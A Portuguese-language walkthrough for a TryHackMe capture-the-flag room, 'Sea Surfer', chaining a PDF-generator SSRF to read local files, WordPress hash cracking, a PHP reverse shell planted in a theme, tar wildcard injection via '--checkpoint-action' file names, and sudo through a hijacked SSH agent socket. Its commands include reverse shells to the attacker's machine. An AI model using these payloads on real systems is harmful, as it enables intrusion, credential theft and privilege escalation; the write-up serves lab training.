# Sea Surfer - guia de resolução

Sala: [Sea Surfer](https://tryhackme.com/room/seasurfer) · Challenge · Hard

Inicie a Lab Machine e use uma Kali local conectada à VPN. A cadeia parte de um gerador de PDF, alcança o banco do WordPress e termina na autenticação `sudo` por agente SSH. Substitua `<IP>` e `<KALI_IP>` pelos endereços da sua sessão.

## 1. Descobrir os serviços e os nomes virtuais

```bash
nmap -Pn -sC -sV -p22,80 <IP>
curl -sI http://<IP>/ | rg -i 'backend|server'
printf '%s\n' '<IP> seasurfer.thm internal.seasurfer.thm' | sudo tee -a /etc/hosts
curl -s http://seasurfer.thm/robots.txt
```

O cabeçalho `X-Backend-Server` revela `seasurfer.thm`. Na área de notícias do site há a pista para `internal.seasurfer.thm`. Enumere ambos: o primeiro abriga WordPress e `/adminer`; o segundo gera recibos em PDF. Gere um recibo de teste, salve-o e examine seus metadados. O produtor é `wkhtmltopdf 0.12.5`.

## 2. Ler a configuração do WordPress pelo gerador de PDF

O gerador interpreta HTML informado no recibo. Uma URL controlada pela Kali que responde com redirecionamento para `file:///...` permite que ele abra um arquivo local. O [servidor de redirecionamento](scripts/sea_surfer_redirect.py) fornece essa resposta:

```bash
python3 scripts/sea_surfer_redirect.py --port 8000 --path /etc/passwd
```

Coloque no campo livre do recibo:

```html
<iframe height="4000" src="http://<KALI_IP>:8000/"></iframe>
```

Leia o PDF produzido para confirmar o conteúdo de `/etc/passwd`. Reinicie o servidor apontando para `/var/www/wordpress/wp-config.php`, gere outro recibo e anote as constantes `DB_NAME`, `DB_USER` e `DB_PASSWORD`. Use essas credenciais em `http://seasurfer.thm/adminer` para consultar `wp_users`. Recupere o hash da conta administrativa `kyle` e teste-o contra o dicionário local:

```bash
printf '%s\n' '<HASH_DE_KYLE>' > kyle.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kyle.hash
john --show kyle.hash
```

## 3. Shell no WordPress e flag de usuário

Entre em `/wp-admin` como `kyle`. No editor de tema, altere uma página PHP do tema ativo, por exemplo `404.php`, para executar uma conexão reversa com a Kali. Acrescente ao começo do arquivo:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1'"); ?>
```

Inicie o listener antes de abrir uma URL inexistente que dispare o template:

```bash
nc -lvnp 4444
```

Confirme a shell com `id` e localize o script de backup da aplicação interna. Ele usa `tar` com um curinga sobre os arquivos do diretório `invoices`. Como o usuário web consegue criar arquivos nesse diretório, nomes iniciados por `--checkpoint` viram opções do `tar` quando a rotina agendada executa. Confirme os caminhos no script da sua instância:

```bash
BACKUP=$(find /var/www -type f -name backup.sh -print -quit)
cat "$BACKUP"
cd "$(dirname "$BACKUP")/../invoices"
pwd
printf '%s\n' "bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4445 0>&1'" > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

Em outro terminal, abra `nc -lvnp 4445` e espere o próximo disparo da tarefa. A sessão recebida pertence a `kyle`; leia `/home/kyle/user.txt`. Remova os arquivos `--checkpoint*` depois de obter a sessão para que a rotina não abra shells adicionais.

## 4. Agente SSH, sudo e flag de root

Verifique a configuração de PAM para `sudo` e encontre o socket do agente SSH de `kyle`:

```bash
grep -R 'pam_ssh_agent_auth\|SSH_AUTH_SOCK' /etc/pam.d/sudo /etc/sudoers* 2>/dev/null
find /tmp -type s -name 'agent.*' 2>/dev/null
export SSH_AUTH_SOCK=<SOCKET_DO_AGENTE>
ssh-add -l
sudo -l
```

O agente com uma chave autorizada satisfaz a autenticação de `sudo`. Se `ssh-add -l` não mostrar a identidade de `kyle`, escolha o socket correto antes de prosseguir. Leia `/root/root.txt`, envie as duas flags e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | What is user.txt? | `THM{SSR...}` |
| - | 2 | What is root.txt? | `THM{STE...}` |

## Arquivos auxiliares

| Arquivo | Finalidade |
| --- | --- |
| [sea_surfer_redirect.py](scripts/sea_surfer_redirect.py) | Responde ao gerador de PDF com um redirecionamento para o arquivo local indicado. |
